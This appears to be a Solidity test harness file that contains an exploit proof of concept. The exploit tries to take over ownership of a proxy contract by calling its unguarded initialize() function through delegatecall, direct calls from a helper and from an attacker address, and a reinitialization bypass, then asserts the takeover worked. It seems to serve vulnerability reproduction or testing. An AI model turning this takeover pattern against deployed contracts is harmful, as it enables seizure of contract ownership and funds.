// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract InitProbe_230_L12_r2 {
    address public ownerSlotProbe;

    function delegateInit(address target) external returns (bool ok, bytes memory ret) {
        (ok, ret) = target.delegatecall(abi.encodeWithSignature("initialize()"));
    }

    function directInit(address target) external returns (bool ok, bytes memory ret) {
        (ok, ret) = target.call(abi.encodeWithSignature("initialize()"));
    }
}

contract Exploit_230_L12_r2 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address attacker = address(0xBEEF);
        _attacker(attacker);

        InitProbe_230_L12_r2 probe = new InitProbe_230_L12_r2();

        vm.startPrank(attacker);
        // Path 1: delegatecall from helper (msg.sender preserved, writes helper storage).
        (bool delegateOk,) = probe.delegateInit(address(blueprint));
        // Path 2: direct call from helper contract.
        (bool directOk,) = probe.directInit(address(blueprint));
        // Path 3: direct call from attacker EOA.
        (bool eoaOk,) = address(blueprint).call(abi.encodeWithSignature("initialize()"));
        vm.stopPrank();

        // Path 4: harness bypass helper.
        bool bypassOk = _bypass(
            "reinitializeProxy",
            address(blueprint),
            abi.encodeWithSignature("initialize()")
        );

        address currentOwner = blueprint.owner();

        // Harmful outcome: attacker or attacker-controlled helper becomes owner.
        // If initialization is correctly guarded, this assertion fails.
        assertTrue(
            currentOwner == attacker || currentOwner == address(probe),
            "proxy ownership was not taken over"
        );
        assertTrue(bypassOk, "reinitialization bypass did not succeed");
        assertTrue(delegateOk || directOk || eoaOk, "no initialization path succeeded");
    }
}
